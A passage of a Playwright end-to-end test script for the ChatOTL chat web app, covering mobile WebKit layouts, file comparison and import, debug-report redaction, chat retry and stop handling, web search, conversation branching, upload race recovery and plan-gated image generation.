      await verifyWorkspaceDraftGuard(page);
      assert.equal(await retryWorkspaceLoad.count(), 0);
      console.log('WebKit initial workspace retry passed at ' + viewport.width + 'px.');
      const fileScope = page.getByRole('combobox', { name: 'Project file search scope', exact: true });
      const fileSearch = page.getByRole('searchbox', { name: 'Filter project files', exact: true });
      await fileScope.selectOption('saved');
      await fileSearch.fill('fixture match beta');
      await page.getByText('1 matching line · first at 430', { exact: true }).waitFor();
      await fileScope.selectOption('previous');
      await page.getByText('No files match your search.', { exact: true }).waitFor();
      await page.getByRole('button', { name: 'Clear search', exact: true }).tap();
      await fileScope.selectOption('path');
      const list = page.getByRole('list', { name: 'Project files', exact: true });
      await list.getByRole('button', { name: 'src/index.js Updated', exact: true }).tap();
      const preview = page.getByRole('region', { name: 'File preview', exact: true });
      await preview.getByRole('button', { name: 'Compare changes', exact: true }).tap();
      const comparison = preview.getByRole('region', { name: 'File change comparison', exact: true });
      await comparison.getByText('+2 added · −2 removed lines', { exact: true }).waitFor();
      const changesNav = comparison.getByRole('group', { name: 'Navigate changes' });
      await changesNav.getByText('2 change groups', { exact: true }).waitFor();
      const lineJump = comparison.getByRole('group', { name: 'Go to file line' });
      await comparison.getByRole('checkbox', { name: 'Hide unchanged sections', exact: true }).check();
      await lineJump.getByRole('textbox', { name: 'Line number' }).fill('100');
      await lineJump.getByRole('button', { name: 'Go to line' }).click();
      await lineJump.getByText('Saved line 100 · unchanged sections shown', { exact: true }).waitFor();
      assert.equal(await comparison.getByRole('checkbox', { name: 'Hide unchanged sections', exact: true }).isChecked(), false);
      await lineJump.getByRole('combobox', { name: 'Version' }).selectOption('before');
      await lineJump.getByRole('textbox', { name: 'Line number' }).fill('250');
      await lineJump.getByRole('button', { name: 'Go to line' }).click();
      await lineJump.getByText('Previous line 250', { exact: true }).waitFor();
      await comparison.getByText('Page 2 of 3', { exact: true }).waitFor();
      await lineJump.getByRole('textbox', { name: 'Line number' }).fill('9999');
      await lineJump.getByRole('button', { name: 'Go to line' }).click();
      await lineJump.getByText('Enter a line number that exists in the selected version.', { exact: true }).waitFor();
      await comparison.getByRole('button', { name: 'Previous lines', exact: true }).click();
      await changesNav.getByRole('button', { name: 'Next change', exact: true }).tap();
      await changesNav.getByText('Change 1 of 2', { exact: true }).waitFor();
      await comparison.getByText('Page 2 of 3', { exact: true }).waitFor();
      await changesNav.getByRole('button', { name: 'Next change', exact: true }).tap();
      await changesNav.getByText('Change 2 of 2', { exact: true }).waitFor();
      await comparison.getByText('Page 3 of 3', { exact: true }).waitFor();
      await changesNav.getByRole('button', { name: 'Previous change', exact: true }).tap();
      await changesNav.getByText('Change 1 of 2', { exact: true }).waitFor();
      const find = comparison.getByRole('searchbox', { name: 'Find in comparison' });
      await find.fill('fixture');
      await comparison.getByRole('checkbox', { name: 'Changed lines only', exact: true }).check();
      await comparison.getByText('4 matching lines', { exact: true }).waitFor();
      await find.fill('fixture match');
      await comparison.getByText('2 matching lines', { exact: true }).waitFor();
      await comparison.getByRole('button', { name: 'Next match', exact: true }).tap();
      await comparison.getByText('Match 1 of 2', { exact: true }).waitFor();
      await comparison.getByText('Page 2 of 3', { exact: true }).waitFor();
      const lineViewport = comparison.locator('[aria-label="Compared file lines"]');
      assert.ok(await lineViewport.evaluate(el => el.scrollWidth > el.clientWidth));
      await comparison.getByRole('checkbox', { name: 'Wrap long lines', exact: true }).check();
      assert.ok(await lineViewport.evaluate(el => el.scrollWidth <= el.clientWidth + 1));
      await comparison.getByRole('button', { name: 'Next match', exact: true }).tap();
      await comparison.getByText('Match 2 of 2', { exact: true }).waitFor();
      await comparison.getByText('Page 3 of 3', { exact: true }).waitFor();
      await comparison.getByText('fixture match beta', { exact: true }).waitFor();
      await comparison.getByRole('checkbox', { name: 'Hide unchanged sections', exact: true }).check();
      await comparison.getByText('2 matching lines', { exact: true }).waitFor();
      assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > document.documentElement.clientWidth), false);
      assert.deepEqual(errors, []);
      await page.screenshot({ path: join(screenshotDir, 'signed-in-webkit-comparison-' + viewport.width + '.png') });
      console.log('Signed-in WebKit comparison search, wrapping and compact navigation passed at ' + viewport.width + 'px.');
      await page.getByText('Export selected saved files', { exact: true }).tap();
      await page.getByRole('checkbox', { name: 'src/index.js', exact: true }).check();
      const mobileZipPromise = page.waitForEvent('download');
      await page.getByRole('button', { name: 'Download selected ZIP', exact: true }).tap();
      const mobileZip = await mobileZipPromise;
      const mobileZipChunks = [];
      for await (const chunk of await mobileZip.createReadStream()) mobileZipChunks.push(chunk);
      const mobileZipFiles = unzipSync(Buffer.concat(mobileZipChunks));
      assert.deepEqual(Object.keys(mobileZipFiles), ['project/src/index.js']);
      assert.equal(strFromU8(mobileZipFiles['project/src/index.js']), after.join('\n'));
      await page.getByText('Export selected saved files', { exact: true }).tap();
      const beforeRevert = structuredClone(workspaceRuns.find(run => run.workspace_id === workspaceId).steps.at(-1));
      await preview.getByRole('button', { name: 'Close comparison', exact: true }).tap();
      await preview.getByRole('button', { name: 'Show previous version', exact: true }).tap();
      await preview.getByRole('button', { name: 'Restore previous contents', exact: true }).tap();
      const revertResponse = page.waitForResponse(response => response.request().method() === 'POST' && /\/api\/workspaces\/runs\/[^/]+\/revision$/.test(response.url()));
      await page.getByRole('button', { name: 'Confirm previous contents', exact: true }).tap();
      const restored = await revertResponse;
      assert.equal(restored.status(), 201, await restored.text());
      await page.getByText('Manual revision · Not AI reviewed', { exact: true }).waitFor();
      const revised = workspaceRuns.find(run => run.workspace_id === workspaceId);
      assert.deepEqual(revised.steps.at(-2), beforeRevert);
      assert.equal(revised.steps.at(-1).files.find(file => file.path === 'src/index.js').content, before.join('\n'));
      const beforeCreate = structuredClone(revised.steps.at(-1));
      await page.getByRole('button', { name: 'New file', exact: true }).tap();
      await page.getByLabel('File path', { exact: true }).fill('touch-notes.txt');
      await page.getByRole('textbox', { name: 'Initial file contents (optional)', exact: true }).fill('Touch-created notes');
      const revisionResponse = page.waitForResponse(response => response.request().method() === 'POST' && /\/api\/workspaces\/runs\/[^/]+\/revision$/.test(response.url()));
      await page.getByRole('button', { name: 'Create file', exact: true }).tap();
      const response = await revisionResponse;
      assert.equal(response.status(), 201, await response.text());
      await page.getByRole('list', { name: 'Project files', exact: true }).getByRole('button', { name: 'touch-notes.txt Added', exact: true }).waitFor();
      const changedRun = workspaceRuns.find(run => run.workspace_id === workspaceId);
      assert.deepEqual(changedRun.steps.at(-2), beforeCreate);
      assert.equal(changedRun.steps.at(-1).files.find(file => file.path === 'touch-notes.txt').content, 'Touch-created notes');
      assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > document.documentElement.clientWidth), false);
      assert.deepEqual(errors, []);
      console.log('Signed-in WebKit initial-content revision passed at ' + viewport.width + 'px.');
      const beforeImport = structuredClone(changedRun.steps.at(-1));
      await page.getByRole('button', { name: 'Import text files', exact: true }).tap();
      const importPanel = page.getByRole('region',{name:'Import project text files',exact:true});
      const upload = importPanel.getByLabel('Choose text files', { exact: true });
      await upload.setInputFiles([{name:'touch-notes.txt',mimeType:'text/plain',buffer:Buffer.from('overwrite')}]);
      await importPanel.getByRole('alert').filter({hasText:'An imported file already exists.'}).waitFor();
      assert.equal(await page.getByRole('button',{name:'Save imported files',exact:true}).isDisabled(),true);
      await upload.setInputFiles([{name:'invalid.txt',mimeType:'text/plain',buffer:Buffer.from([255,254])}]);
      await importPanel.getByRole('alert').filter({hasText:'Selected files must contain valid UTF-8 text.'}).waitFor();
      assert.equal(await page.getByRole('button',{name:'Save imported files',exact:true}).isDisabled(),true);
      await upload.setInputFiles([{name:'notes-import.txt',mimeType:'text/plain',buffer:Buffer.from('Imported notes 😀')},{name:'config.json',mimeType:'application/json',buffer:Buffer.from('{"enabled":true}')}]);
      await page.getByRole('list',{name:'Files ready to import',exact:true}).waitFor();
      const importResponse = page.waitForResponse(response => response.request().method() === 'POST' && /\/api\/workspaces\/runs\/[^/]+\/revision$/.test(response.url()));
      await page.getByRole('button',{name:'Save imported files',exact:true}).tap();
      const imported = await importResponse;
      assert.equal(imported.status(),201,await imported.text());
      await page.getByRole('list',{name:'Project files',exact:true}).getByRole('button',{name:'notes-import.txt Added',exact:true}).waitFor();
      const importedRun = workspaceRuns.find(run=>run.workspace_id===workspaceId);
      assert.deepEqual(importedRun.steps.at(-2),beforeImport);
      assert.equal(importedRun.steps.at(-1).files.find(file=>file.path==='notes-import.txt').content,'Imported notes 😀');
      assert.equal(importedRun.steps.at(-1).files.find(file=>file.path==='config.json').content,'{"enabled":true}');
      assert.equal(await page.evaluate(()=>document.documentElement.scrollWidth>document.documentElement.clientWidth),false);
      console.log('Signed-in WebKit atomic text import passed at ' + viewport.width + 'px.');
      const authenticatedUser = page.waitForResponse(response =>
        new URL(response.url()).pathname === '/auth/v1/user' && response.status() === 200);
      await page.goto(appOrigin + '/chat');
      await authenticatedUser;
      const composer = page.getByRole('textbox', { name: 'Chat message' });
      await composer.fill('Show formatted fixture');
      assert.equal(await composer.inputValue(), 'Show formatted fixture');
      const sendFormatted = page.getByRole('button', { name: 'Send message', exact: true }).and(page.locator('button:enabled'));
      await sendFormatted.waitFor();
      await sendFormatted.tap();
      const responseTable = page.getByRole('region', { name: 'Response table' });
      await responseTable.getByRole('columnheader', { name: 'Item', exact: true }).waitFor();
      await responseTable.getByRole('cell', { name: 'Ready', exact: true }).waitFor();
      assert.equal(await responseTable.getAttribute('tabindex'), '0');
      if (viewport.width < 768) assert.ok(await responseTable.evaluate(el => el.scrollWidth > el.clientWidth), 'WebKit tables must scroll locally.');
      assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > document.documentElement.clientWidth), false);
      await page.screenshot({ path: join(screenshotDir, 'signed-in-webkit-table-' + viewport.width + '.png') });
      console.log('WebKit Markdown table rendering and responsive containment passed at ' + viewport.width + 'px.');
      // Add local fixture history only: no provider requests or production data.
      const historyId = randomUUID();
      conversations.push({id:historyId,title:'Café archive planning',model:'deepseek-chat',updated_at:'2020-01-01T12:00:00Z'});
      for (let index = 0; index < 24; index++) {
        messages.push({id:randomUUID(),conversation_id:historyId,user_id:user.id,role:index%2?'assistant':'user',
          content:'History fixture message '+index+' — '+('Read this earlier saved message. '.repeat(8)),created_at:new Date(Date.UTC(2020,0,1,12,index)).toISOString()});
      }
      await page.reload();
      if (viewport.width < 768) await page.getByRole('button',{name:'Open conversations',exact:true}).tap();
      const historySearch = page.getByRole('textbox',{name:'Search conversations',exact:true});
      await historySearch.fill('planning cafe');
      const archived = page.getByRole('region',{name:'Older',exact:true});
      await archived.getByRole('button',{name:'Café archive planning',exact:true}).waitFor();
      await historySearch.fill('no such history fixture');
      await page.getByText('No matching conversations.',{exact:true}).waitFor();
      await page.getByRole('button',{name:'Clear conversation search',exact:true}).tap();
      assert.equal(await historySearch.inputValue(),'');
      assert.equal(await historySearch.evaluate(el=>el===document.activeElement),true);
      await archived.getByRole('button',{name:'Café archive planning',exact:true}).tap();
      const messageArea = page.getByRole('region',{name:'Conversation messages',exact:true});
      await messageArea.getByText(/History fixture message 23/).waitFor();
      await page.waitForFunction(()=> {
        const area=document.querySelector('[aria-label="Conversation messages"]');
        return area && area.scrollHeight-area.clientHeight-area.scrollTop<=2;
      });
      await messageArea.evaluate(el=>{el.scrollTop=0;});
      const jumpToEnd = page.getByRole('button',{name:'Jump to latest message',exact:true});
      await jumpToEnd.waitFor();
      assert.equal(await messageArea.evaluate(el=>el.scrollTop),0);
      await jumpToEnd.tap();
      await jumpToEnd.waitFor({state:'hidden'});
      assert.ok(await messageArea.evaluate(el=>el.scrollHeight-el.clientHeight-el.scrollTop<=2));
      assert.equal(await messageArea.evaluate(el=>el===document.activeElement),true);
      console.log('WebKit grouped history search and transcript jump passed at '+viewport.width+'px.');
      await verifyConversationManagement(page, viewport);
      await verifyComposerLimit(page);
      await verifySettingsLayout(page, viewport);
      await context.close();
      continue;
    }
    await page.goto(appOrigin + '/chat?debug=1');
    const debugPanel = page.getByRole('complementary', { name: 'Developer debugging console' });
    await debugPanel.waitFor();
    await page.evaluate(async () => {
      await fetch('/api/other-debug-test?secret=fixture-private-query');
      window.dispatchEvent(new CustomEvent('chatotl:debug-event', { detail: {
        code: 'WORKSPACE_FAILED', attempts: 5, maxSteps: 10, message: 'fixture-private-content',
      } }));
    });
    const report = debugPanel.getByRole('textbox', { name: 'Debug report' });
    await page.waitForFunction(() => document.querySelector('[aria-label="Debug report"]')?.value.includes('WORKSPACE_FAILED'));
    const debug = JSON.parse(await report.inputValue());
    assert.ok(debug.entries.some(entry => entry.code === 'HTTP_ERROR' && entry.status === 404 && entry.endpoint === '/api/other'));
    assert.ok(debug.entries.some(entry => entry.code === 'WORKSPACE_FAILED' && entry.attempts === 5));
    assert.doesNotMatch(await report.inputValue(), /fixture-private/);
    await debugPanel.getByRole('button', { name: 'Copy debug report' }).click();
    assert.match(await page.evaluate(() => navigator.clipboard.readText()), /WORKSPACE_FAILED/);
    await debugPanel.getByRole('button', { name: 'Clear entries' }).click();
    assert.equal(JSON.parse(await report.inputValue()).entries.length, 0);
    await debugPanel.getByRole('button', { name: 'Disable debug' }).click();
    await debugPanel.waitFor({ state: 'hidden' });
    await verifySettingsLayout(page, viewport);
    await page.getByRole('button', { name: 'Enable temporary developer console' }).click();
    await debugPanel.waitFor();
    await debugPanel.getByRole('button', { name: 'Disable debug' }).click();
    await debugPanel.waitFor({ state: 'hidden' });
    const instructions = page.getByRole('textbox', { name: 'How should ChatOTL respond?' });
    await instructions.fill(fixtureInstructions);
    const ideaButtons = page.getByRole('checkbox', { name: 'Offer idea buttons in new chat replies', exact: true });
    const savePreferences = page.getByRole('button', { name: 'Save preferences', exact: true });
    const savedPreferences = page.getByText('Preferences saved.', { exact: true });
    assert.equal(await ideaButtons.isChecked(), true);
    await savePreferences.click();
    await savedPreferences.waitFor();
    assert.equal(personalInstructions, fixtureInstructions);
    assert.equal(chatIdeaButtons, true);
    await page.reload();
    await page.locator('#personal-instructions:enabled').waitFor();
    assert.equal(await instructions.inputValue(), fixtureInstructions);
    await page.getByRole('link', { name: /back to chat/i }).click();
    await page.waitForURL(appOrigin + '/chat');
    const plugins = page.getByRole('button', { name: 'Plugins', exact: true });
    const picker = page.getByRole('dialog', { name: 'Plugins' });
    await plugins.and(page.locator('button:enabled')).waitFor();
    await plugins.focus();
    await page.keyboard.press('Enter');
    await picker.getByRole('button', { name: /web search/i }).waitFor();
    assert.equal(await picker.getByRole('button', { name: /attach a file/i }).count(), 0, 'Attachments are not plugins.');
    if (viewport.width < 768) {
      assert.equal(overviewRequests.length, 0, 'A closed mobile sidebar must not fetch project overviews.');
    }
    await page.screenshot({ path: join(screenshotDir, `plugin-picker-${viewport.width}.png`) });
    await page.keyboard.press('Escape');
    await picker.waitFor({ state: 'hidden' });
    assert.ok(await plugins.evaluate((button) => button === document.activeElement), 'Escape restores focus.');
    if (viewport.width < 768) {
      const overviewRequest = page.waitForRequest(request => request.url().includes('/api/workspaces/runs?overview=true'));
      await page.getByRole('button', { name: 'Open conversations' }).click();
      await overviewRequest;
      assert.equal(overviewRequests.length, 1, 'Opening the sidebar loads its project overview on demand.');
      const drawer = page.getByRole('dialog', { name: 'Conversations', exact: true });
      const dismiss = drawer.getByRole('button', { name: 'Dismiss conversations' });
      await dismiss.waitFor();
      await page.waitForFunction(() => document.activeElement?.getAttribute('aria-label') === 'Dismiss conversations');
      assert.equal(await drawer.getAttribute('aria-modal'), 'true');
      await drawer.getByRole('link', { name: 'Settings', exact: true }).focus();
      await page.keyboard.press('Tab');
      assert.ok(await drawer.evaluate(element => element.contains(document.activeElement)), 'Tab wraps within the mobile conversation drawer.');
      await page.keyboard.press('Escape');
      await drawer.waitFor({ state: 'hidden' });
      const menuTrigger = page.getByRole('button', { name: 'Open conversations' });
      await page.waitForFunction(() => document.activeElement?.getAttribute('aria-label') === 'Open conversations');
      assert.equal(await menuTrigger.getAttribute('aria-expanded'), 'false');
      await menuTrigger.click();
      await dismiss.click();
      await drawer.waitFor({ state: 'hidden' });
      assert.equal(await menuTrigger.getAttribute('aria-expanded'), 'false');
      console.log('Mobile sidebar: zero initial overview requests; one on opening.');
    }
    await plugins.click();
    await picker.getByRole('button', { name: /image generation/i }).click();
    await page.getByRole('textbox', { name: 'Image prompt' }).waitFor();
    const attach = page.getByRole('button', { name: 'Attach a file', exact: true });
    const fileChooser = page.waitForEvent('filechooser');
    await attach.click();
    await fileChooser;
    await plugins.click();
    await picker.getByRole('button', { name: /regular chat/i, pressed: true }).click();
    const composer = page.getByRole('textbox', { name: 'Chat message' });
    const send = page.getByRole('button', { name: 'Send message' });
    const attachmentBox = await attach.boundingBox();
    const sendControlBox = await send.boundingBox();
    assert.ok(attachmentBox && sendControlBox && attachmentBox.width >= 44 && attachmentBox.height >= 44 && attachmentBox.x < sendControlBox.x, 'Attachment is a 44px left-hand composer control.');
    if (viewport.width < 768) {
      const singleLine = await composer.boundingBox();
      assert.ok(singleLine && singleLine.height >= 44, 'Composer must provide a comfortable touch target.');
      await composer.fill('First line\nSecond line\nThird line');
      const expanded = await composer.boundingBox();
      assert.ok(expanded && expanded.height > singleLine.height, 'Multiline composer expands to fit the draft.');
      await page.setViewportSize({ width: viewport.width, height: 390 });
      await page.waitForFunction(() => document.querySelector('.chat-workspace').getBoundingClientRect().height <= innerHeight + 1);
      const sendBox = await send.boundingBox();
      assert.ok(sendBox && sendBox.y >= 0 && sendBox.y + sendBox.height <= 391, 'Send remains visible in a short viewport.');
      assert.ok(sendBox.width >= 44 && sendBox.height >= 44, 'Send meets the minimum touch target.');
      await composer.fill('');
      await page.setViewportSize(viewport);
      await page.waitForFunction(() => document.querySelector('.chat-composer textarea').getBoundingClientRect().height <= 46);
      assert.ok(await composer.evaluate(element => element.style.height !== ''), 'Legacy composer uses measured height.');
      console.log('Legacy composer fallback: multiline expansion, short viewport, and draft reset passed.');
    }
    const sendText = async (text) => {
      await composer.fill(text);
      await send.click();
    };
    await sendText('My first fixture message');
    await page.getByText('A saved fixture reply.', { exact: true }).waitFor();
    assert.equal(await page.getByRole('region', { name: 'Choose a direction', exact: true }).count(), 0);
    assert.deepEqual(searchQueries, [], 'Regular chat must never call the search provider.');
    await page.getByRole('button', { name: 'Copy reply' }).click();
    await page.getByRole('button', { name: 'Copied' }).waitFor();
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), 'A saved fixture reply.');
    const downloadPromise = page.waitForEvent('download');
    await page.getByRole('button', { name: 'Download conversation' }).click();
    const download = await downloadPromise;
    const reader = await download.createReadStream();
    let transcript = '';
    for await (const chunk of reader) transcript += chunk.toString();
    assert.match(transcript, /You:\nMy first fixture message/);
    assert.match(transcript, /ChatOTL:\nA saved fixture reply\./);

    await sendText('Preserve my unsaved draft');
    await page.getByText('Could not send your message. Please try again.', { exact: true }).waitFor();
    assert.equal(await composer.inputValue(), 'Preserve my unsaved draft');
    await sendText(interruptedPrompt);
    await page.getByText('Response failed. Please retry.', { exact: true }).waitFor();
    assert.equal(await page.getByText('Unfinished fixture text', { exact: true }).count(), 0);
    assert.ok(messages.some(({ content }) => content === interruptedPrompt));
    assert.deepEqual(messages.filter(({ role }) => role === 'assistant').map(({ content }) => content),
      ['A saved fixture reply.']);

    await composer.fill('Keep this draft for my next message.');
    await plugins.click();
    await picker.getByRole('button', { name: /web search/i }).click();
    const retryReply = page.getByRole('button', { name: 'Retry reply', exact: true });
    await retryReply.click();
    const recovered = page.getByText(retriedAnswer, { exact: true }).locator('..');
    await recovered.getByRole('button', { name: 'Copy reply', exact: true }).waitFor();
    assert.equal(await composer.inputValue(), 'Keep this draft for my next message.');
    assert.equal(messages.filter(({ content }) => content === interruptedPrompt).length, 1);
    assert.equal(messages.filter(({ content }) => content === retriedAnswer).length, 1);
    assert.equal(interruptedAttempts, 2);
    assert.deepEqual(searchQueries, []);
    assert.equal(await retryReply.count(), 0);

    await plugins.click();
    await picker.getByRole('button', { name: /regular chat/i }).click();
    await sendText(unconfirmedPrompt);
    await page.getByText('Could not confirm the reply was saved. Reopen this chat to check.', { exact: true }).waitFor();
    assert.equal(messages.filter(({ content }) => content === unconfirmedAnswer).length, 1);
    await retryReply.click();
    await page.getByText(unconfirmedAnswer, { exact: true }).waitFor();
    assert.equal(unconfirmedAttempts, 1, 'Saved reply recovery must not call the provider again.');
    assert.equal(messages.filter(({ content }) => content === unconfirmedAnswer).length, 1);

    await sendText('Stop the fixture reply');
    const partial = page.getByText('Partial reply to discard.', { exact: true });
    await partial.waitFor();
    const pendingDownloadPromise = page.waitForEvent('download');
    await page.getByRole('button', { name: 'Download conversation' }).click();
    let pendingTranscript = '';
    for await (const chunk of await (await pendingDownloadPromise).createReadStream()) pendingTranscript += chunk.toString();
    assert.match(pendingTranscript, /Stop the fixture reply/);
    assert.doesNotMatch(pendingTranscript, /Partial reply to discard/);
    await composer.fill('A draft typed during generation');
    await page.getByRole('button', { name: 'Stop reply', exact: true }).click();
    await page.getByText('Reply stopped. Your message was saved.', { exact: true }).waitFor();
    await partial.waitFor({ state: 'hidden' });
    assert.equal(await composer.inputValue(), 'A draft typed during generation');
    for (let attempt = 0; !providerStopped && attempt < 40; attempt++) await delay(100);
    assert.equal(providerStopped, true, 'Stopping must close the provider connection.');
    await retryReply.click();
    await page.getByText('Recovered stopped reply.', { exact: true }).locator('..').getByRole('button', { name: 'Copy reply' }).waitFor();
    assert.equal(stoppedAttempts, 2);
    assert.equal(messages.filter(({ content }) => content === 'Stop the fixture reply').length, 1);
    assert.equal(await composer.inputValue(), 'A draft typed during generation');

    await plugins.click();
    await picker.getByRole('button', { name: /web search/i }).click();
    await page.getByText('Web Search is on. Your current message is sent to an external search provider.', { exact: true }).waitFor();
    await sendText('Find today’s fixture news');
    await page.getByText('Fixture news [1].', { exact: true }).waitFor();
    const sourceLink = page.getByRole('link', { name: 'Fixture News', exact: true });
    assert.equal(await sourceLink.getAttribute('href'), fixtureSource);
    assert.deepEqual(searchQueries, ['Find today’s fixture news']);

    await sendText('Search outage');
    await page.getByText('Web Search is temporarily unavailable. Turn it off to send a regular chat.', { exact: true }).waitFor();
    assert.deepEqual(searchQueries, ['Find today’s fixture news', 'Search outage']);

    await page.reload();
    if (viewport.width < 768) await page.getByRole('button', { name: 'Open conversations' }).click();
    await page.getByRole('button', { name: 'My first fixture message' }).click();
    await page.getByText('A saved fixture reply.', { exact: true }).waitFor();
    await page.getByText(unconfirmedAnswer, { exact: true }).waitFor();
    await sourceLink.waitFor();
    const sourceConversation = conversations[0].id;
    const firstReply = page.getByText('A saved fixture reply.', { exact: true }).locator('..');
    const branchResponsePromise = page.waitForResponse(response =>
      new URL(response.url()).pathname === '/api/chat/branch' &&
      response.request().method() === 'POST');
    await firstReply.getByRole('button', { name: 'Branch text from here' }).click();
    const branchResponse = await branchResponsePromise;
    const branchPayload = await branchResponse.json().catch(() => null);
    console.log('Branch API response at ' + viewport.width + 'px: ' +
      JSON.stringify({ status: branchResponse.status(), payload: branchPayload }));
    if (branchPayload?.conversation?.id) {
      const branchFixture = conversations.find(row => row.id === branchPayload.conversation.id);
      const copiedMessages = messages.filter(row => row.conversation_id === branchPayload.conversation.id);
      console.log('Branch fixture write: ' + JSON.stringify({
        conversation: branchFixture ?? null,
        copiedMessageCount: copiedMessages.length,
        copiedRoles: copiedMessages.map(row => row.role),
      }));
    }
    const branchVisibility = await page.locator('.chat-topbar').evaluate(element => {
      const heading = element.querySelector('h1');
      const inspect = (node) => {
        const style = getComputedStyle(node);
        const rect = node.getBoundingClientRect();
        return {
          tag: node.tagName,
          id: node.id || null,
          className: typeof node.className === 'string' ? node.className : null,
          display: style.display,
          visibility: style.visibility,
          opacity: style.opacity,
          position: style.position,
          rect: { x: rect.x, y: rect.y, width: rect.width, height: rect.height },
          inert: node.hasAttribute('inert'),
          ariaHidden: node.getAttribute('aria-hidden'),
        };
      };
      const ancestors = [];
      for (let node = heading; node && ancestors.length < 7; node = node.parentElement) ancestors.push(inspect(node));
      return {
        drawerExpanded: document.querySelector('[aria-label="Open conversations"]')?.getAttribute('aria-expanded'),
        sidebarDisplay: document.querySelector('#chat-conversation-sidebar')
          ? getComputedStyle(document.querySelector('#chat-conversation-sidebar')).display : 'missing',
        title: heading?.textContent?.trim() ?? '',
        ancestors,
      };
    });
    console.log('Branch navigation visibility state at ' + viewport.width + 'px: ' + JSON.stringify(branchVisibility));
    await page.getByRole('heading', { name: 'Branch: My first fixture message' }).waitFor();
    const branch = conversations.find(({ id }) => id !== sourceConversation);
    assert.ok(branch, 'Expected a second conversation');
    assert.deepEqual(messages.filter(({ conversation_id }) => conversation_id === branch.id).map(({ content }) => content),
      ['My first fixture message', 'A saved fixture reply.']);
    assert.ok(messages.some(({ content, conversation_id }) => conversation_id === sourceConversation && content === 'Fixture news [1].'));
    if (viewport.width < 768) await page.getByRole('button', { name: 'Open conversations' }).click();
    await page.getByRole('link', { name: 'Plans & pricing', exact: true }).waitFor();
    await page.getByRole('button', { name: 'Combine conversations', exact: true }).click();
    await page.getByRole('button', { name: 'My first fixture message', exact: true }).click();
    await page.getByRole('button', { name: 'Branch: My first fixture message', exact: true }).click();
    await page.getByRole('button', { name: 'Combine (2)', exact: true }).click();
    await page.getByText(/I combined 2 chats/).waitFor();
    assert.equal(fusionSources.length, 2);

    const uploadPicker = page.waitForEvent('filechooser');
    await attach.click();
    const upload = await uploadPicker;
    let registrationStatuses = [];
    let initialRegistrationMissing = true;
    const loseRegistrationResponse = async route => {
      if (route.request().method() !== 'POST') return route.fallback();
      const payload = route.request().postDataJSON();
      if (initialRegistrationMissing) {
        initialRegistrationMissing = false;
        return route.fulfill({ status: 503, json: { error: 'Fixture registration not started.' } });
      }
      let release;
      const gate = new Promise(resolve => { release = resolve; });
      registrationRace = { id: payload.id, reads: 0, gate, release };
      try {
        const responses = await Promise.all([route.fetch(), route.fetch()]);
        registrationStatuses = responses.map(response => response.status()).sort((a, b) => a - b);
        assert.equal(registrationRace.reads, 2, 'Both requests must reach the initial document lookup.');
        assert.deepEqual(registrationStatuses, [201, 409], 'Only the unique claim may publish.');
        // The successful registration committed, but its browser response was lost.
        await route.fulfill({ status: 503, json: { error: 'Fixture registration response lost.' } });
      } finally {
        release();
        registrationRace = null;
      }
    };
    await page.route('**/api/files', loseRegistrationResponse);
    try {
      await upload.setFiles({ name: 'fixture.txt', mimeType: 'text/plain', buffer: Buffer.from(fixtureFileText) });
      await page.getByText('Fixture registration not started.', { exact: true }).waitFor();
      assert.equal(documents.length, 0);
      assert.equal(storage.size, 1);
      await page.getByRole('button', { name: 'Retry registration', exact: true }).click();
      await page.getByText('Fixture registration response lost.', { exact: true }).waitFor();
      await page.getByRole('button', { name: 'Saved files', exact: true }).click();
      const savedPicker = page.getByRole('dialog', { name: 'Saved files', exact: true });
      const savedSearch = savedPicker.getByRole('textbox', { name: 'Search saved files' });
      await savedSearch.fill('not-a-match');
      await savedPicker.getByText('No matching files.', { exact: true }).waitFor();
      await savedSearch.fill('fixture');
      const recoveredFile = savedPicker.getByRole('button', { name: 'fixture.txt', exact: true });
      await recoveredFile.waitFor();
      assert.deepEqual(registrationStatuses, [201, 409]);
      assert.equal(storage.size, 1, 'An ambiguous browser response must never delete the committed upload.');
      assert.equal(documents.length, 1);
      assert.equal(documents[0].status, 'ready');
      assert.equal(chunks.filter(({ document_id }) => document_id === documents[0].id).length, 1);
      assert.ok(chunks.some(({ content }) => content === fixtureFileText));
      assert.equal(linkedDocs.filter(({ document_id }) => document_id === documents[0].id).length, 1);
      await recoveredFile.click();
      assert.equal(await recoveredFile.getAttribute('aria-pressed'), 'true');
      await savedPicker.getByRole('button', { name: 'Done', exact: true }).click();
      await page.getByRole('button', { name: 'Detach fixture.txt', exact: true }).waitFor();
      assert.equal(await page.getByRole('button', { name: 'Saved files', exact: true }).evaluate(el => el === document.activeElement), true);
      console.log(`Concurrent attachment claim and lost-response recovery passed at ${viewport.width}px.`);
    } finally {
      await page.unroute('**/api/files', loseRegistrationResponse);
    }
    // Temporary synthetic candidates test the complete browser/API/provider path.
    // The fixture does not implement PostgreSQL stemming; the database test does.
    const originalChunk = chunks.find(({ document_id }) => document_id === documents[0].id);
    const originalText = originalChunk.content;
    originalChunk.content += ' file';
    const extras = Array.from({ length: 50 }, (_, i) => ({
      document_id: documents[0].id, user_id: documents[0].user_id, chunk_index: i + 1,
      content: i === 16 ? 'file say ranked evidence marker' : i === 49 ? 'file say outside candidate window marker' : 'file ordinary archive',
    }));
    chunks.push(...extras);
    try {
      await sendText('What does my file say?');
      const answer = page.getByText('The file provides a tide pool schedule. [file:fixture.txt chunk:1]', { exact: true });
      await answer.waitFor();
      const existingAnswers = await answer.count();
      rankedRetrievalAvailable = true;
      await sendText('What does my file say?');
      await answer.nth(existingAnswers).waitFor();
    } finally {
      rankedRetrievalAvailable = false;
      originalChunk.content = originalText;
      chunks = chunks.filter(row => !extras.includes(row));
    }
    console.log(`Ranked file context and ten-excerpt cap passed at ${viewport.width}px.`);
    const fusionTitle = conversations[0].title;
    await plugins.click();
    await picker.getByRole('button', { name: 'Image generation', exact: false }).click();
    const imagePrompt = page.getByRole('textbox', { name: 'Image prompt' });
    const generate = page.getByRole('button', { name: 'Generate image' });
    await imagePrompt.fill('A fixture postcard');
    await generate.click();
    await page.getByText('Image generation is available on Pro and Unlimited plans.', { exact: false }).waitFor();
    assert.deepEqual(imageRequests, [], 'A free request must stop before contacting the image provider.');

    subscription = { plan: 'pro', status: 'active' };
    await imagePrompt.fill('A fixture postcard');
    await generate.click();
    const image = page.getByRole('img', { name: 'Generated image: A fixture postcard', exact: true });
    await image.waitFor();
    await image.evaluate((element) => element.decode());
